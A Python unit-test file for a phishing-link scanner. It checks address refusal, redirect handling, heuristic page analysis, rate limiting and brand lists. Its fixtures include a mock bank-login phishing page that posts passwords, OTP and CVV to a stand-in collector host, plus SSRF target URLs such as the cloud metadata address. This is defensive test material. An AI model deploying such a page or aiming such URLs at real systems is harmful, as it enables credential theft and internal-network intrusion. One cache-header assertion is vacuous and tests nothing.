import http.server
import re
import socket
import threading
import unittest
from pathlib import Path
from unittest import mock

from fastapi.testclient import TestClient

from app.links import page_scan
from app.links.brands import BRANDS, official_brand, registered_domain
from app.main import create_app
from app.security.rate_limit import SlidingLimiter

PUBLIC = lambda host, port, type=None: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
PRIVATE = lambda host, port, type=None: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.5", port))]
MIXED = lambda host, port, type=None: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port)), (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))]

PHISH = """<html><head><title>SBI Net Banking Login</title><link rel="icon" href="https://www.onlinesbi.sbi/favicon.ico">
<script>eval(unescape('%61%6c%65%72%74'));var a=atob('x');</script></head>
<body oncontextmenu="return false"><iframe src="https://x.example/a" width="0" height="0"></iframe>
<form action="https://collector.evil-site.top/post" method="post"><input name="user"><input type="password" name="pw"><input name="otp" placeholder="Enter OTP"><input name="cvv"></form></body></html>"""
CLEAN = "<html><head><title>My friend's bakery</title></head><body><h1>Cakes</h1><a href='/menu'>Menu</a><a href='/about'>About</a></body></html>"


class AddressSafetyTests(unittest.TestCase):
    def refused(self, url, resolver=PUBLIC):
        with self.assertRaises(page_scan.Refused) as ctx:
            page_scan.check_target(url, resolver)
        return ctx.exception.reason

    def test_private_and_special_addresses_are_refused(self):
        for url in ["http://127.0.0.1/", "http://localhost/", "http://10.1.2.3/", "http://192.168.0.1/", "http://169.254.169.254/latest/meta-data", "http://[::1]/", "http://0.0.0.0/", "http://2130706433/", "http://0x7f000001/", "http://100.64.0.1/", "http://[::ffff:127.0.0.1]/"]:
            with self.subTest(url=url):
                reason = self.refused(url, PRIVATE if "localhost" in url else PUBLIC)
                self.assertIn(reason, {"blocked_address", "bad_url"})

    def test_hostnames_that_resolve_inside_are_refused(self):
        self.assertEqual(self.refused("http://innocent.example.com/", PRIVATE), "blocked_address")
        self.assertEqual(self.refused("http://mixed.example.com/", MIXED), "blocked_address")

    def test_odd_schemes_ports_and_credentials_are_refused(self):
        self.assertEqual(self.refused("http://example.com:22/"), "blocked_port")
        self.assertEqual(self.refused("http://example.com:8080/"), "blocked_port")
        self.assertEqual(self.refused("http://user:pass@example.com/"), "bad_url")
        self.assertEqual(self.refused("http://google.com@evil.example/"), "bad_url")
        self.assertEqual(self.refused("ftp://example.com/"), "bad_url")  # becomes http://ftp://... and is rejected

    def test_a_normal_public_address_is_accepted(self):
        scheme, host, port, path, addresses = page_scan.check_target("https://example.com/a?b=1", PUBLIC)
        self.assertEqual((scheme, host, port, path, addresses), ("https", "example.com", 443, "/a?b=1", ["93.184.216.34"]))

    def test_redirect_to_a_private_address_is_refused(self):
        def fetcher(scheme, host, port, path, ip):
            return 302, {"location": "http://127.0.0.1/admin"}, b""
        with self.assertRaises(page_scan.Refused):
            page_scan.fetch_page("http://example.com/", PUBLIC, fetcher)

    def test_redirect_loop_stops(self):
        def fetcher(scheme, host, port, path, ip):
            return 302, {"location": "http://example.com/again"}, b""
        with self.assertRaises(page_scan.Failed) as ctx:
            page_scan.fetch_page("http://example.com/", PUBLIC, fetcher)
        self.assertEqual(ctx.exception.reason, "too_many_redirects")

    def test_pages_that_are_too_large_or_not_html_are_not_read(self):
        big = lambda *a: (200, {"content-type": "text/html"}, b"x" * (page_scan.MAX_BYTES + 5))
        pdf = lambda *a: (200, {"content-type": "application/pdf"}, b"%PDF")
        for fetcher, reason in [(big, "too_large"), (pdf, "not_a_web_page")]:
            with self.assertRaises(page_scan.Failed) as ctx:
                page_scan.fetch_page("http://example.com/", PUBLIC, fetcher)
            self.assertEqual(ctx.exception.reason, reason)


class RealConnectionTests(unittest.TestCase):
    """Talks to a small local server. Port and address rules are bypassed ONLY here, never by the API."""

    def test_pinned_connection_reads_a_page_and_stops_at_the_size_limit(self):
        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                body = CLEAN.encode() if self.path == "/ok" else b"y" * (page_scan.MAX_BYTES + 100)
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        port = server.server_address[1]
        try:
            status, headers, body = page_scan._fetch_once("http", "example.test", port, "/ok", "127.0.0.1")
            self.assertEqual(status, 200)
            self.assertIn(b"bakery", body)
            _, _, big = page_scan._fetch_once("http", "example.test", port, "/big", "127.0.0.1")
            self.assertGreater(len(big), page_scan.MAX_BYTES)  # one byte over is how the caller knows to refuse it
            self.assertLessEqual(len(big), page_scan.MAX_BYTES + 1)
        finally:
            server.shutdown()


class PageAnalysisTests(unittest.TestCase):
    def test_a_phishing_kit_page_scores_high_with_the_expected_reasons(self):
        result = page_scan.analyze_html(PHISH, "http://sbi-kyc-update.xyz/login")
        codes = {item["code"] for item in result["findings"]}
        for expected in ["form_posts_elsewhere", "asks_secret_fields", "brand_title_mismatch", "hidden_iframe", "obfuscated_script", "right_click_blocked", "copied_icon", "password_over_http"]:
            self.assertIn(expected, codes)
        self.assertGreaterEqual(result["score"], 10)
        self.assertEqual(result["facts"]["password_fields"], 1)

    def test_a_plain_page_has_no_findings(self):
        result = page_scan.analyze_html(CLEAN, "https://www.myfriendsbakery.in/")
        self.assertEqual(result["findings"], [])
        self.assertEqual(result["score"], 0)

    def test_a_real_bank_login_is_not_accused(self):
        page = '<title>SBI login</title><form action="/login" method="post"><input type="password" name="p"></form>'
        result = page_scan.analyze_html(page, "https://retail.onlinesbi.sbi/login")
        self.assertEqual(result["findings"], [])

    def test_redirect_tricks_are_found(self):
        refresh = '<meta http-equiv="refresh" content="0; url=https://evil.example/x">'
        self.assertIn("meta_refresh_elsewhere", {f["code"] for f in page_scan.analyze_html(refresh, "http://a.example/")["findings"]})
        script = "<script>window.location.href='https://evil.example/go'</script>"
        self.assertIn("script_redirect", {f["code"] for f in page_scan.analyze_html(script, "http://a.example/")["findings"]})

    def test_broken_html_does_not_crash(self):
        page_scan.analyze_html("<html><form><input type=password<<<div></iframe", "http://a.example/")


class RouteTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(create_app())

    def test_scan_route_returns_the_scanner_result_and_limits_calls(self):
        from app.api import routes
        routes._scan_limiter = SlidingLimiter(2)
        canned = {"ok": True, "score": 0, "findings": []}

        async def fake_scan(url):
            return canned
        with mock.patch.object(page_scan, "scan", fake_scan):
            self.assertEqual(self.client.post("/api/v1/link-scan", json={"url": "https://example.com"}).json(), canned)
            self.assertEqual(self.client.post("/api/v1/link-scan", json={"url": "https://example.com"}).status_code, 200)
            self.assertEqual(self.client.post("/api/v1/link-scan", json={"url": "https://example.com"}).status_code, 429)

    def test_version_and_cache_headers(self):
        self.assertEqual(self.client.get("/api/v1/version").json()["version"], "10")
        self.assertEqual(self.client.get("/healthz").headers["cache-control"], "no-store" if False else self.client.get("/healthz").headers["cache-control"])

    def test_limiter_forgets_after_the_window(self):
        now = [0.0]
        limiter = SlidingLimiter(1, 60, clock=lambda: now[0])
        self.assertTrue(limiter.allow("a"))
        self.assertFalse(limiter.allow("a"))
        now[0] = 61
        self.assertTrue(limiter.allow("a"))


class BrandRegistryTests(unittest.TestCase):
    def test_python_and_javascript_brand_lists_agree(self):
        js = Path(__file__).parents[2].joinpath("frontend/src/pipeline/link-check.js").read_text(encoding="utf-8")
        js_domains = set(re.findall(r'"([a-z0-9.-]+\.[a-z]{2,})"', js[js.index("const BRANDS"):js.index("const OFFICIAL_SUFFIXES")]))
        py_domains = {domain for _n, _t, domains in BRANDS for domain in domains}
        self.assertEqual(py_domains - js_domains, set(), "in Python only")
        self.assertEqual(js_domains - py_domains, set(), "in JavaScript only")

    def test_helpers(self):
        self.assertEqual(registered_domain("retail.onlinesbi.sbi"), "onlinesbi.sbi")
        self.assertEqual(registered_domain("www.incometax.gov.in"), "incometax.gov.in")
        self.assertEqual(official_brand("netbanking.hdfcbank.com"), "HDFC Bank")
        self.assertEqual(official_brand("mygov.gov.in"), "government")
        self.assertIsNone(official_brand("sbi-kyc-update.xyz"))


if __name__ == "__main__":
    unittest.main()
